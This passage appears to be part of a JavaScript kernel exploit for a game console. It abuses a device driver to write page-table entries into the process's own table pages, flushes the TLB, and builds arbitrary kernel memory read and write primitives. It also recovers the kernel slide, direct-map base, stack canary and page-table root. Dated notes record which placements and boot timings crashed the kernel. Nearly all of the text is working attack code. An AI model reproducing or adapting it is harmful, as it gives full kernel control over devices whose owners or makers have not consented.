            var first = Number(base + BigInt(OFF.buf)), i;
            for (i = 0; i < data.length; i += 1) bytes[first + i] = data[i];
            var w = await callPolled(SYS.write,
                [pipeW, at(OFF.buf), BigInt(data.length)]);
            if (!w.ok || w.rawReturn !== BigInt(data.length))
                return {ok: false, why: "write-" + (w.ok ? "short" : w.errno)};
            var r = await callPolled(SYS.read, [pipeR, va, BigInt(data.length)]);
            if (!r.ok || r.rawReturn !== BigInt(data.length))
                return {ok: false, why: "read-" + (r.ok ? "short" : r.errno)};
            return {ok: true};
        }
        /* The processor keeps translations of recently used addresses. The
         * entry behind the address a write maps is replaced with every
         * write, and nothing tells the processor, so before such an address
         * is used again EVICT_PAGES other pages are touched: more than the
         * translation cache holds. */
        var evict = null;
        function tlbFlush() {
            if (evict === null) {
                try { evict = new Uint8Array(new ArrayBuffer(EVICT_PAGES * 0x1000)); }
                catch (error) { evict = false; }
                if (evict) for (var i0 = 0; i0 < evict.length; i0 += 0x1000) evict[i0] = 1;
            }
            if (!evict) return 0;
            var acc = 0, i;
            for (i = 0; i < evict.length; i += 0x1000) { evict[i] = acc & 255; acc += evict[i] + 1; }
            return acc;
        }

        /* ---- one write through one of the ranges ---- */
        /* A 16 KiB page mapped over the four table entries that hold the
         * flag, touched, and unmapped: the kernel puts a real mapping there
         * and then zeroes the entries. Used before the first write (so that
         * the low half of range 0's first entry is zero) and before every
         * reuse of ranges 0 and 1. */
        async function clearFlag(p, n, quiet) {
            var va = flagAddress(p), re, t, un;
            re = await mmapFixed(va, 0x4000n);
            if (!quiet) await trace(n, "clear" + p.j + "-mmap", re.ok ? (re.rawReturn === va ? "ok" : hex64(re.rawReturn)) : "errno-" + re.errno);
            if (!re.ok || re.rawReturn !== va) return "mmap-" + re.errno;
            t = await call(SYS.thr_self, [va]);
            if (!quiet) await trace(n, "clear" + p.j + "-touch", t.ok ? "ok" : "errno-" + t.errno);
            if (!t.ok) return "touch-" + t.errno;
            un = await call(SYS.munmap, [va, 0x4000n]);
            if (!quiet) await trace(n, "clear" + p.j + "-munmap", un.ok ? "ok" : "errno-" + un.errno);
            if (!un.ok) return "munmap-" + un.errno;
            resets += 1;
            return null;
        }
        /* Two more writes: a new object (the driver would push the same node
         * twice otherwise), at the same address, with the flags of ranges 0
         * and 1 gone. */
        async function nextCycle(n) {
            await mark(n, "cycle-begin", {cycle: cycle});
            await dropObject();
            if (!(await createObject())) throw new Error("krw-no-object-again");
            if (!(await objectAlive(object))) throw new Error("krw-object-moved");
            for (var j = 0; j < RANGES; j += 1) usedIn[j] = (j > 1 || j === pinned) ? 1 : 0;
            for (j = 0; j < 2; j += 1) {
                if (usedIn[j]) continue;
                var why = await clearFlag(plans[j], n);
                if (why) throw new Error("krw-flag-reset-" + why);
            }
            /* a guessed object not placed yet: the flag may be at any of
             * the other places */
            var altSet2 = shiftList();
            for (var ai2 = 0; ai2 < altSet2.length && objectGuess === 1; ai2 += 1)
                for (j = 0; j < 2 && objectGuess === 1; j += 1) {
                    if (usedIn[j]) continue;
                    var altP = plan(object + BigInt(altSet2[ai2]) * 0x4000n, j, selfSlot);
                    if (altP === null) throw new Error("krw-plan-unusable-alt-" + j);
                    why = await clearFlag(altP, n, negSteps > 0 ? 1 : 0);
                    if (why) throw new Error("krw-flag-reset-alt-" + why);
                }
            cycle += 1;
            extra.cycles = cycle;
            extra.resets = resets;
            if (cycle > MAX_CYCLES) throw new Error("krw-out-of-cycles");
            await trace(n, "cycle-done", {cycle: cycle, handle: hex64(handle)});
        }
        function freeRange(only) {
            if (only !== undefined) return (!usedIn[only] && only !== pinned) ? only : -1;
            for (var i = 0; i < RANGES; i += 1) if (!usedIn[i]) return i;
            return -1;
        }
        /* Map physical page pa with `flags` through the next unused range
         * (or through range `only`) and return `count` bytes of it from
         * byte `skip`, or null when the driver refused (the range is spent
         * either way). */
        /* ---- before a range is written (a console whose object lies above
         * 2 GiB) ---- */
        /* Every region of the range, at every place the object may have, is
         * asked for its table page, and a region without one is made again:
         * mapped, its first page touched. (The regions cannot be asked for
         * pages of the engine's: a read of an untouched page of our own
         * mapping maps a zero page and goes on, so every page answers
         * "mapped".) Says -1 when a table page cannot be had, else 0. */
        var writtenRange = [0, 0, 0, 0];
        function rangePages(p) {
            var pages = p.pages.slice(), set = shiftList(), i, k, shifted;
            for (k = 0; k < set.length; k += 1) {
                shifted = pagesOf(p.x + BigInt(set[k]) * 0x4000n);
                for (i = 0; i < shifted.length; i += 1)
                    if (pages.indexOf(shifted[i]) < 0) pages.push(shifted[i]);
            }
            return pages;
        }
        async function regionGuard(p) {
            var pages = rangePages(p), i, va, got;
            for (i = 0; i < pages.length; i += 1) {
                va = pages[i] << 9n;
                if ((await oneProbe(ptAlias(selfSlot, va))).cls === 1) continue;
                got = await mmapFixed(va, 0x200000n);               /* without its table page: made again */
                if (!got.ok || got.rawReturn !== va) return -1;
                await call(SYS.thr_self, [va]);
                if ((await oneProbe(ptAlias(selfSlot, va))).cls !== 1) return -1;
            }
            return 0;
        }
        async function plant(pa, flags, count, only, skip) {
            var n = plantCount;
            plantCount += 1;
            var j = -1, pick, guardN;
            for (pick = 0; pick <= RANGES && j < 0; pick += 1) {
                j = freeRange(only);
                if (j < 0) {
                    await nextCycle(n);
                    j = freeRange(only);
                }
                if (j < 0) break;
                if (objectHigh) {
                    guardN = await regionGuard(plans[j]);
                    if (guardN < 0) {
                        usedIn[j] = 1;
                        j = -1;
                        extra.guardBad = (extra.guardBad || 0) + 1;
                    } else if (writtenRange[j] !== 1)
                        await mark(n, "guard-" + plans[j].j, 0);
                }
            }
            if (j < 0) throw new Error(objectHigh && extra.guardBad ? "krw-ranges-no-table-page" : "krw-out-of-ranges");
            /* an object for the write when the one before was destroyed
             * with its node */
            await ensureObject();
            usedIn[j] = 1;
            writtenRange[j] = 1;
            var p = plans[j];
            /* what the object's list begins with, for after the write */
            var head = linkMode === "restore" ? await kread64(object + 0x40n) : null;
            await mark(n, "write-begin-" + p.j, {pa: hex64(pa), handle: hex64(handle), port: port});
            /* the first write says that the driver answered and that the
             * page was read: two lines the page waits for */
            var beganWrite = clockNow();
            var io = await blast(p, pa | flags);
            if (n === 0)
                await trace(n, "blast-out-" + p.j, (io.ok ? hex64(io.rawReturn) : "errno-" + io.errno) +
                    " " + Math.round(clockNow() - beganWrite) + "ms");
            /* The page is read while the object is as it is (a read may be of
             * a page that changes when an object goes, its own table page for
             * one); then the node is taken off the list before a line is
             * sent, for the page waits for the lines of the first writes. */
            var good = io.ok && io.rawReturn === 0n, rd = null, rd2 = null, moved = 0, guessOn = 1, ons = [];
            if (good) {
                blasted[p.j] = 1;
                lastPte[p.j] = pa | flags;
                tlbFlush();
                rd = await readUser(pteAddress(p) + BigInt(skip || 0), count);
                if (n === 0) await trace(n, "read-out-" + p.j, rd.ok ? "ok" : rd.why);
                /* The object was guessed at the start of its run. The write was
                 * made (the driver answered 0). The entry is where it was planned
                 * when the read answers a byte that is not zero. All zeros, or a
                 * read refused, may mean the object is one step further on, the
                 * other place it can have in the run: then the write landed one
                 * step further on too, and nothing else maps that address, so
                 * the page is asked for there. The plans follow; this range is
                 * spent (the caller goes on with the next). Zeros at both
                 * places: the page is zeros; the guess stays open and the next
                 * write asks again. */
                if (objectGuess === 1) {
                    if (rd.ok && !allZero(rd.bytes)) objectGuess = 0;     /* the guess was right */
                    else {
                        /* the other places it can have: one and two steps
                         * further on, then one, two and three steps back (a
                         * 2 MiB region each) */
                        var tryList = shiftList();
                        for (var ti = 0; ti < tryList.length && rd2 === null; ti += 1) {
                            var on = tryList[ti];
                            var rdOn = await readUser(pteAddress(p) + BigInt(on) * 0x800000n + BigInt(skip || 0), count);
                            if (rdOn.ok && !allZero(rdOn.bytes)) { rd2 = rdOn; guessOn = on; }
                            else ons.push([on, rdOn.ok ? "zeros" : rdOn.why]);
                        }
                    }
                }
            }
            if (linkMode === "destroy") {
                var gone = await dropObject();
                unlinks.destroy += 1;
                await mark(n, "object-dropped-" + p.j,
                    gone && gone.ok ? hex64(gone.rawReturn) : "errno-" + (gone ? gone.errno : "none"));
            } else if (linkMode === "restore") await unlinkNode(head, n, p);
            else if (good) keptNodes += 1;
            await trace(n, "write-done-" + p.j, io.ok ? hex64(io.rawReturn) : "errno-" + io.errno);
            if (!good) {
                refused += 1;
                lastRefusal = "ioctl-" + (io.ok ? hex64(io.rawReturn) : io.errno);
                return null;
            }
            await trace(n, "read-" + p.j, rd.ok ? "ok" : rd.why);
            for (var oi = 0; oi < ons.length; oi += 1)
                await trace(n, shiftLabel(ons[oi][0]) + p.j, ons[oi][1]);
            if (rd2 !== null) {
                await trace(n, shiftLabel(guessOn) + p.j, rd2.ok ? "ok" : rd2.why);
                if (rd2.ok && !allZero(rd2.bytes)) {
                    object += BigInt(guessOn) * 0x4000n;
                    for (var j2 = 0; j2 < RANGES; j2 += 1) {
                        var np = plan(object, j2, selfSlot);
                        if (np === null) throw new Error("krw-plan-unusable-" + j2);
                        plans[j2] = np;
                    }
                    objectGuess = 0;
                    if (negSteps > 0) { negSteps = 0; guessSteps = 0; }   /* placed: no other place asked for */
                    extra.objectStep = guessOn;
                    if (dmCache) dmCache.clear();
                    await mark(n, "object-one-step-on", {objectHex: hex64(object)});
                    moved = 1;
                }
            }
            if (!rd.ok || moved) { refused += 1; lastRefusal = moved ? "object-moved" : rd.why; return null; }
            lastRefusal = null;
            return {ok: true, bytes: rd.bytes, plan: p, va: pteAddress(p)};
        }

        /* ---- after a table page of ours is mapped writable (vP) ---- */
        /* declared here; the functions themselves are given below, once our
         * own page is mapped (readPhys, writePhys, kvaPa: "pages of our own";
         * slotVa) */
        var slotVa = null, readPhys = null, writePhys = null, kvaPa = null;
        async function kread(kva, count) {
            var out = new Uint8Array(count), done = 0;
            while (done < count) {
                var pa = await kvaPa(kva + BigInt(done));
                var off = Number(pa & 0xfffn), n = Math.min(count - done, 0x1000 - off);
                out.set((await readPhys(pa & ~0xfffn, 0x1000)).subarray(off, off + n), done);
                done += n;
            }
            return out;
        }
        async function kread64(kva) {
            return u64(await kread(kva, 8), 0);
        }
        async function kwrite(kva, data) {
            var done = 0;
            while (done < data.length) {
                var pa = await kvaPa(kva + BigInt(done));
                var n = Math.min(data.length - done, 0x1000 - Number(pa & 0xfffn));
                await writePhys(pa, data.slice(done, done + n));
                done += n;
            }
        }
        async function kwrite64(kva, value) {
            await kwrite(kva, new Uint8Array(leBytes(value)));
        }
        async function kwrite32(kva, value) {
            await kwrite(kva, new Uint8Array(le32(value)));
        }
        /* The close in force until our own page is mapped: vP is 0n for the
         * whole time this binding exists (no run reaches between the mapping
         * of the page and the replacing of this function), so a run that
         * stops before the helper page has nothing to put back. */
        async function closeTables() {
            return 0;
        }

        try {
            if (core.selfSlot === null) throw new Error("krw-self-map-slot-unknown");
            /* the two strings the page once passed in (expected pages of the kernel's
             * image) were only checked to exist, never read: they are not asked for */
            /* The run goes on without the leak ("pt mode"): slide, the map's
             * start and the guard are derived from the page tables and the
             * image's own bytes once our own writes work (see ptDeriveCore).
             * The page of this release passes no leak: slide and link come
             * out of the derivation below. */
            slide = 0n;
            link = LINK_BASE_1422;
            extra.ptMode = 1;

            /* ---- the object ---- */
            putBytes(OFF.path, DCE_PATH);
            bytes[Number(base + BigInt(OFF.path)) + DCE_PATH.length] = 0;
            var opened = await callPolled(SYS.open, [at(OFF.path), 0n, 0n]);
            if (!opened.ok || opened.rawReturn > 0x7fffffffn)
                throw new Error("krw-device-open-" + (opened.ok ? "fd" : opened.errno));
            fd = opened.rawReturn;
            /* The object is looked for in the band the logs show (see
             * findObject); the hints are tried only when the band has
             * nothing. */
            var hints = Array.isArray(options.objectHints) ? options.objectHints : DEFAULT_HINTS;
            var fast = false, i, j, o;
            object = await findObject(hints);
            if (!hitHint)
                await emit("OBJECT", Object.freeze({hints: hints.length, atHint: null,
                    objectHex: hex64(object), handleHex: hex64(handle), port: port,
                    portKind: portKind, portOrder: Object.freeze(PORT_ORDER.slice()),
                    portTried: Object.freeze(portTried.map(function (x) { return Object.freeze(x); }))}));
            /* the object above 2 GiB: the writes come from an object on
             * another port (see HIGH_PORT_ORDER); this one is destroyed now
             * and the first write makes the new one */
            var objectHigh = object >= KMAP + SEARCH_HI;
            if (objectHigh) {
                await dropObject();
                port = -1; portKind = "";
                PORT_ORDER = HIGH_PORT_ORDER.slice();
                extra.objectHigh = 1;
            }
            /* (29 November 2026, such a console: the first write went through
             * in 8 of 8 runs in which the search named the place right above
             * the end of the worker thread's kernel stack, and killed the
             * kernel in 17 of 17 in which it named a place one or two steps
             * above it, or 37 to 178 MiB away. The kernel's one fatal step
             * for this write is a table page that is not there, and a write
             * that lands one or two table pages BELOW the planned ones is
             * what an object that begins one or two steps below the named
             * place makes: the search asks whether pages are mapped without
             * the object, and the kernel stack of the very thread that asks
             * can be sitting in the object's first pages then. So the object
             * is taken as not placed yet, both ways. With both places asked
             * for, five runs of five on such a console went through the same
             * day, one and two steps back; a third step back is asked for as
             * well.) */
            if (objectHigh) {
                objectGuess = 1;
                guessSteps = Math.max(guessSteps, 2);
                negSteps = 3;
                extra.objectGuess = 1;
            }
            await emit("PORT", Object.freeze({objectHigh: objectHigh ? 1 : 0,
                order: Object.freeze(PORT_ORDER.slice()),
                stackGap: null}));

            /* ---- where the writes land ---- */
            for (j = 0; j < RANGES; j += 1) {
                var p = plan(object, j, core.selfSlot);
                if (p === null) throw new Error("krw-plan-unusable-" + j);
                plans.push(p);
            }
            for (j = 0; j < RANGES; j += 1)
                for (o = 0; o < RANGES; o += 1)
                    if (o !== j && plans[o].ptePage === plans[j].ptePage)
                        throw new Error("krw-ranges-share-a-table-page");
            var pteOff = [], tailOff = [], k, n2, seen2;
            for (j = 0; j < RANGES; j += 1) {
                pteOff.push(Number(plans[j].pteSlot) * 8);
                tailOff.push(Number((plans[j].x + SELF_OFF) & 0xfffn));
            }
            await emit("PLANS", Object.freeze(plans.map(function (q) {
                return Object.freeze({j: q.j, targetHex: hex64(q.target), indexHex: hex64(q.index),
                    userAddressHex: hex64(pteAddress(q)), tablePages: q.pages.length,
                    flagAddressHex: hex64(flagAddress(q))});
            })));

            /* ---- our table pages: one whole 2 MiB region per page ---- */
            var pages = [];
            for (j = 0; j < RANGES; j += 1)
                for (k = 0; k < plans[j].pages.length; k += 1) {
                    seen2 = false;
                    for (n2 = 0; n2 < pages.length; n2 += 1) if (pages[n2] === plans[j].pages[k]) seen2 = true;
                    if (!seen2) pages.push(plans[j].pages[k]);
                }
            /* a guessed object may be one or two steps further on, or (a
             * console whose object lies above 2 GiB) one to three steps back:
             * the table pages its writes would touch then are mapped as well,
             * so that a wrong first guess writes into table pages of ours
             * and nowhere else */
            var extraPages = 0;
            if (objectGuess === 1) {
                extra.objectGuess = 1;
                var shiftSet = shiftList();
                for (var si = 0; si < shiftSet.length; si += 1)
                for (j = 0; j < RANGES; j += 1) {
                    var on = shiftSet[si];
                    var shifted = pagesOf(plans[j].x + BigInt(on) * 0x4000n);
                    for (k = 0; k < shifted.length; k += 1) {
                        for (n2 = 0; n2 < pages.length && pages[n2] !== shifted[k]; n2 += 1) {}
                        if (n2 === pages.length) { pages.push(shifted[k]); extraPages += 1; }
                    }
                }
            }
            pages.sort(byValue);
            var inUse = 0;
            for (i = 0; i < pages.length; i += 1)
                if ((await oneProbe(ptAlias(selfSlot, pages[i] << 9n))).cls !== 0) inUse += 1;
            if (inUse !== 0) throw new Error("krw-ranges-in-use-" + inUse);
            var mapped = 0, wrong = 0, va;
            for (i = 0; i < pages.length; i += 1) {
                va = pages[i] << 9n;
                var got = await mmapFixed(va, 0x200000n);
                if (!got.ok || got.rawReturn !== va) { wrong += 1; continue; }
                regions.push([va, 0x200000n]);
                await call(SYS.thr_self, [va]);
                if ((await oneProbe(ptAlias(selfSlot, va))).cls === 1) {
                    mapped += 1;
                    owner[hex64(pages[i])] = pages[i];
                }
            }
            await emit("REGIONS", Object.freeze({pages: pages.length, aliasMapped: mapped,
                mmapFailed: wrong, forGuess: extraPages}));
            if (wrong !== 0 || mapped !== pages.length)
                throw new Error("krw-regions-incomplete-" + mapped + "-" + pages.length);
            var piped = await call(SYS.pipe2, [at(OFF.pipeFds), 0n]);
            if (!piped.ok || piped.rawReturn !== 0n) throw new Error("krw-pipe");
            pipeR = BigInt(view.getInt32(Number(base + BigInt(OFF.pipeFds)), true));
            pipeW = BigInt(view.getInt32(Number(base + BigInt(OFF.pipeFds)) + 4, true));
            /* the low half of the first entry of range 0's flag page must be
             * zero before the first write (a reused table page can hold bytes) */
            for (j = 0; j < 2; j += 1) {
                var why0 = await clearFlag(plans[j], plantCount);
                if (why0) throw new Error("krw-flag-preclear-" + why0);
            }
            /* a guessed object: the flag may be at any of the other places;
             * there too it must be zero before a write (the trace lines exist
             * only for the places the earliest proven runs traced) */
            var altSet = shiftList();
            for (var ai = 0; ai < altSet.length && objectGuess === 1; ai += 1)
                for (j = 0; j < 2 && objectGuess === 1; j += 1) {
                    var alt0 = plan(object + BigInt(altSet[ai]) * 0x4000n, j, selfSlot);
                    if (alt0 === null) throw new Error("krw-plan-unusable-alt-" + j);
                    why0 = await clearFlag(alt0, plantCount, negSteps > 0 ? 1 : 0);
                    if (why0) throw new Error("krw-flag-preclear-alt-" + why0);
                }
            /* ---- the settle gate ----
             * (29 November 2026: on the fat the kernel panicked inside the
             * first driver write of the stage in most boots, and the server's
             * log ties it to how soon after the console's boot the run began:
             * of 10 runs whose page was opened within about 35 s of the boot,
             * 9 panicked at the first write; of 5 opened 84 s or more after
             * it, 1 did.) So the first write can be made to wait until the
             * console has been up a number of seconds the operator gives
             * (options.settle: the page's WK1423Settle, the server's
             * --settle), counted as one of the three ways above counts
             * the time since the boot, so that the wait is right however
             * late the page was opened. Nothing of the driver has been
             * written at this point: the object is made and the flags of the
             * first two ranges are cleared, and nothing else happens until
             * the wait is over. The object itself is destroyed before the
             * wait and made again by the first write: on a port that the
             * system software has left free, the driver makes our object the
             * port's current one as long as it exists (FUN_ffffffff80501d00),
             * and the system's own attempts on the port fail meanwhile; so
             * the port is not held for the minutes of the wait, and whatever
             * takes the port meanwhile is what the driver then answers to
             * ("DPP resource conflict", ignored) instead of walking our
             * lists.
             * The count is asked again after every second at most that was
             * slept, and it ends the wait, not the count of the seconds
             * slept: a clock that runs slow, or stands, cannot hold the run
             * longer than the settle time plus thirty seconds, and then the
             * run goes on as if nothing had been asked (the second row shows
             * what the clock counted). Each row goes to the server before
             * the run goes on (the page waits for it), so that a console
             * that dies in the first write has in the log how long it had
             * been up. When no way answers nothing is waited, and the row
             * says so. The rows name the way that answered (uptimeSource)
             * and, when none did, what went wrong (uptimeWhy); the READY
             * row carries the count in every run. */
            var upNow = await uptime();
            var settle = typeof options.settle === "number" && isFinite(options.settle) && options.settle > 0 ?
                options.settle : 0;
            if (settle > 0) {
                if (upNow.seconds === null)
                    await emit("SETTLE", Object.freeze({uptime: null, settle: settle,
                        uptimeSource: null, uptimeWhy: upNow.why}));
                else if (upNow.seconds < settle) {
                    var sleptMs = 0, capMs = (settle + 30) * 1000, chunkMs;
                    await dropObject();                 /* not held while the console settles */
                    await emit("SETTLE", Object.freeze({uptime: upNow.seconds, settle: settle,
                        wait: settle - upNow.seconds, uptimeSource: upNow.source, uptimeWhy: null}));
                    while (upNow.seconds !== null && upNow.seconds < settle && sleptMs < capMs) {
                        chunkMs = Math.min(1000, Math.ceil((settle - upNow.seconds) * 1000), capMs - sleptMs);
                        await sleep(chunkMs);
                        sleptMs += chunkMs;
                        upNow = await uptime();
                    }
                    await emit("SETTLE", Object.freeze({uptime: upNow.seconds, settle: settle, wait: 0,
                        uptimeSource: upNow.source, uptimeWhy: upNow.why}));
                }
            }
            await emit("READY", Object.freeze({pages: pages.length, resets: resets,
                uptime: upNow.seconds, uptimeSource: upNow.source, uptimeWhy: upNow.why}));


            /* ---- through the kernel's map of memory ----
             * The kernel maps all memory a second time, one to one, from a
             * start above 0xffff800000000000 that is aligned to 1 GiB and
             * differs from boot to boot. Memory comes in two pools: GDDR6
             * from 0, and a DDR5 pool around 34–36 GiB that holds, among
             * other things, the page tables of application processes and
             * their sockets. A kernel pointer therefore is the map's start
             * plus a physical address. The map's start is found through the
             * pointer the routing socket's reply leaves behind: it names the
             * page of our thread's kernel stack the reply was copied from,
             * which still holds the reply's words, the stack's canary among
             * them; a page in the low memory is one of sixteen at most. The
             * words do not keep (every syscall since ran on that stack): when
             * the page does not hold them any more, the reply is asked for
             * again right before the page is read, and its pointer is the one
             * followed from there on.
             * With the map known, every kernel pointer in our kernel stack
             * is a physical address. Three things are looked for behind
             * them: a thread (its process at +8) or a process (its address
             * space at +0x200) whose address space holds a page-table
             * structure at +0x2e8 with the top-level table at +0x20 and the
             * address the processor is given it at +0x28; any page holding that
             * structure (it names itself at +0x1d8); any page that is a
             * top-level table (it names itself through the slot in which the
             * address space maps its own tables). */
            /* Whether the second pool is read at all: a console whose kernel
             * keeps nothing in it, since no page of it is readable. On such
             * a console (a fat, 29 November 2026) a read in that pool killed
             * the kernel, so once it is known nothing names an address in
             * it. The driver object's place decides it (ptPoolOfObject), set
             * before ptDeriveCore (5 December 2026) and again from the
             * derivation's result. */
            var noSecondPool = false;
            /* ...and on such a console the kernel keeps objects above 16 GiB
             * as well (the record of the dynamic loader was there, 0x43e030000,
             * and the process's pages: 29 November 2026): that stretch is
             * memory there. It is taken only once the leak has said the
             * console keeps nothing in the second pool. */
            function paOK(p) {
                if (noSecondPool) {
                    if (p >= 0x880000000n) return false;
                    if (p >= 0x400000000n && p < 0x480000000n) return true;
                }
                return (p >= 0x100000n && p < 0x60000000n) || (p >= 0x60c00000n && p < 0x62800000n) ||
                    (p >= 0x64829000n && p < 0x7f9d0000n) || (p >= 0x100000000n && p < 0x400000000n) ||
                    (p >= 0x880000000n && p < 0x900000000n);
            }
            function kshape(v) { return v >= 0xffff800000000000n && v < 0xffffffff80000000n; }
            var dmCache = new Map(), dmReads = 0, dmLost = 0, beganD = Date.now();
            var m1 = 0n, SD = Number(selfSlot);
            async function dmPage(pa) {
                pa = pa & ~0xfffn;
                if (!paOK(pa)) return null;
                if (dmCache.has(pa)) return dmCache.get(pa);
                if (dmReads >= 1000) return null;
                dmReads += 1;
                var rr = null, tries;
                for (tries = 0; tries < 2 && rr === null; tries += 1)
                    rr = await plant(pa, RO, 0x1000, undefined, 0);
                if (rr === null) { dmLost += 1; return null; }
                dmCache.set(pa, rr.bytes);
                return rr.bytes;
            }
            /* n bytes of an object that begins at byte address pa */
            async function dmObj(pa, n) {
                var b0 = await dmPage(pa), o2, out;
                if (b0 === null) return null;
                o2 = Number(pa & 0xfffn);
                if (o2 + n <= 0x1000) return b0.subarray(o2, o2 + n);
                var b1 = await dmPage(pa + 0x1000n);
                if (b1 === null) return null;
                out = new Uint8Array(n);
                out.set(b0.subarray(o2), 0);
                out.set(b1.subarray(0, n - (0x1000 - o2)), 0x1000 - o2);
                return out;
            }
            async function dumpPage(name, pa) {
                var b = await dmPage(pa), h = "", i5;
                if (b === null) return;
                for (i5 = 0; i5 < 0x1000; i5 += 8) h += ("0000000000000000" + u64(b, i5).toString(16)).slice(-16);
                await emit("DUMP", Object.freeze({name: name, pageHex: hex64(pa & ~0xfffn), hex: h}));
            }
            /* ---- which page proves the start ----
             * In this release there is no leak: the derivation below proves
             * the map's start out of the page tables and the image's own
             * bytes (ptDeriveCore), and the MAP row reports what it found. */
            var canary = 0n;
            var how1 = "";
            /* where the kernel lies (set by the derivation below), the
             * process tables found (the derivation's, or the own step's
             * again), and what the search-behind-pointers rows carry (empty:
             * the derivation proves the kernel, so the search never runs) */
            var chain = null, chainHow = "", chainTries = 0, kstackOf = "", pml4Hits = [], vmHits = [];
            var kernphys, kGuard, cr3K, pm4K, kState, kPool, kWrapped;
            /* the pt mode's primitives over the stage's own: the derivation
             * core is the one the offline tests run */
            var pt = {done: 0, why: null, objectHigh: null, poolWhy: null};
            function ptEnv(linkIn) {
                return Object.freeze({
                    probeMapped: async function (va) {
                        return (await oneProbe(va)).cls === 1 ? 1 : 0;
                    },
                    readPage: async function (pa) { return await dmPage(pa); },
                    readObj: async function (pa, n) { return await dmObj(pa, n); },
                    paReadable: function (p) { return paOK(p); },
                    sd: SD,
                    link: linkIn === undefined ? null : linkIn
                });
            }
            async function ptRow(res) {
                await emit("PTDERIVE", Object.freeze({done: pt.done, why: pt.why,
                    slideHex: res ? hex64(res.slide) : null, kernphysHex: res ? hex64(res.kernphys) : null,
                    m1Hex: res ? hex64(res.m1) : null, canaryHex: res ? hex64(res.canary) : null,
                    cr3Hex: res ? hex64(res.cr3) : null, pm4Hex: res ? hex64(res.pm4) : null,
                    dmSlot: res ? res.dmSlot : null, dmIdx: res ? res.dmIdx : null,
                    walked: res ? res.walked : 0, pool: res ? res.pool : null, reads: dmReads,
                    objectHigh: pt.objectHigh, poolWhy: pt.poolWhy,
                    runs: (res ? res.runs : ptLayoutSeen).map(function (r2) { return [hex64(r2[0]), hex64(r2[1])]; })}));
            }
            {
                /* no leak: slide, the map's start and the guard come out of
                 * the page tables and the image's own bytes (ptDeriveCore).
                 * A check that fails throws krw-pt-derive-<why>: nothing of
                 * the kernel has been written here, the reads were the
                 * driver's own, and the close path puts their entries back. */
                var res, ownT;
                /* 5 December 2026, on the fat console: both pt-mode runs
                 * died at the derivation's first read, the second pool's
                 * image candidate (pa 0x8824cb000 / 0x8946cb000 - the link's
                 * gigabyte remnant over PT_POOL2; the console keeps no
                 * memory there), while the Pro reads the same candidate
                 * first and passes. The leak used to say which consoles
                 * keep nothing in the second pool; pt mode learnt it only
                 * from ptDeriveCore's result, one read too late. The driver
                 * object's place says it instead (ptPoolOfObject): it is
                 * known here already, it is what selects the other model's
                 * ports and guesses, and no read is spent on it. It decides
                 * noSecondPool first, so paOK refuses the second pool,
                 * imageAt takes ptKernphysCands's first-pool candidate, and
                 * everything after the derivation is the fat-proven path.
                 * A refusal is a clean stop like any of the derivation's. */
                pt.objectHigh = objectHigh ? 1 : 0;
                try {
                    ownT = ptPoolOfObject(objectHigh);
                    pt.poolWhy = ownT.poolWhy;
                    noSecondPool = ownT.noSecondPool;
                    res = await ptDeriveCore(ptEnv());
                } catch (error) {
                    pt.why = String(error && error.message ? error.message : error).slice(0, 70);
                    await ptRow(null);
                    throw error;
                }
                pt.done = 1;
                slide = res.slide;
                link = res.link;
                m1 = res.m1;
                canary = res.canary;
                kernphys = res.kernphys;
                kGuard = res.canary;
                cr3K = res.cr3;
                pm4K = res.pm4;
                pml4Bytes = res.page;
                pml4Phys = res.cr3;
                kState = "kernel-found";
                chain = {procVa: 0n, vmVa: 0n, pm4: res.pm4, cr3: res.cr3Raw,
                    named: 1, proc: [], td: 0n};
                chainHow = "the kernel's own table, from page tables";
                kPool = res.pool;
                noSecondPool = res.pool !== "second";
                kWrapped = 0;
                how1 = "page-tables";
                ptRow(res);
            }
            await emit("MAP", Object.freeze({baseHex: m1 === 0n ? null : hex64(m1), how: how1, sigAt: null,
                reads: dmReads, lost: dmLost, ms: Date.now() - beganD, rows: Object.freeze([]),
                again: 0, againWhy: null}));
            if (m1 === 0n) throw new Error("krw-no-map-" + dmReads);
            /* through the map a kernel pointer reaches memory */
            function physOf(v) {
                if (v < m1 || v - m1 >= 0x1000000000n) return -1n;
                return paOK(v - m1) ? v - m1 : -1n;
            }

            /* the kernel pointers behind the reply's words (the leak's stack
             * pages) are not read in this release: the derivation proves the
             * kernel, so the search behind pointers never runs and this list
             * stays empty. The rows below carry it as empty. */
            var list = [];
            extra.stack = Object.freeze({pages: 0, pointers: 0, first: Object.freeze([]), read: 0});

            /* ---- where the kernel lies in memory ----
             * The kernel's image lies in the second pool, at the pool's start
             * plus the kernel's own distance above its first address: the
             * slide that moves it virtually moves it physically just the
             * same (every boot so far agrees). The place is proven before
             * anything is trusted: the stack guard, whose value the leak
             * gave, must stand in the image's guard variable there. The
             * kernel's page-table structure is a fixed object of the image;
             * it holds the top-level table's address twice (through the
             * kernel's map of memory, and as the processor is given it) and
             * the two must agree, and that table must name itself through the
             * slot in which every address space maps its own tables. With
             * this the kernel is reached at once and nothing is looked for
             * behind pointers.
             * In which pool the image lies is taken from the derivation (the
             * driver object's place says which consoles keep nothing in the
             * second pool, and the derivation's own reads say where it is):
             * on a console that keeps nothing there (a fat, 29 November
             * 2026) nothing of the second pool is read, for a read in it
             * killed the kernel. */
            await emit("KADDR", Object.freeze({ok: chain === null ? 0 : 1, state: kState, pool: kPool,
                kernphysHex: kernphys === 0n ? null : hex64(kernphys), slideHex: hex64(slide), wrapped: kWrapped,
                guardOk: kGuard === canary && canary !== 0n ? 1 : 0, guardHex: hex64(kGuard), canaryHex: hex64(canary),
                pml4Hex: cr3K === 0n ? null : hex64(cr3K), pm4Hex: pm4K === 0n ? null : hex64(pm4K),
                reads: dmReads}));
            var selfNamed = 0;
            if (chain !== null) {
                var tD = chain.cr3 & ~0xfffn, eD, bbD, lev;
                for (lev = 0; lev < 3; lev += 1) {
                    bbD = await dmPage(tD);
                    if (bbD === null) break;
                    eD = u64(bbD, SD * 8);
                    if (!(eD & 1n) || (eD & LARGE)) break;
                    tD = eD & ENTRY_MASK;
                }
                bbD = await dmPage(tD);
                selfNamed = bbD !== null && (u64(bbD, SD * 8) & ENTRY_MASK) === (chain.cr3 & ~0xfffn) ? 1 : 0;
                await dumpPage("tables", chain.cr3 & ~0xfffn);
            }
            extra.dmap = Object.freeze({mapHex: hex64(m1), reads: dmReads, lost: dmLost, chain: chain === null ? 0 : 1,
                pml4Pages: Object.freeze(pml4Hits.slice(0, 8)), structurePages: Object.freeze(vmHits.slice(0, 8).map(function (h) { return hex64(h.vmVa); }))});
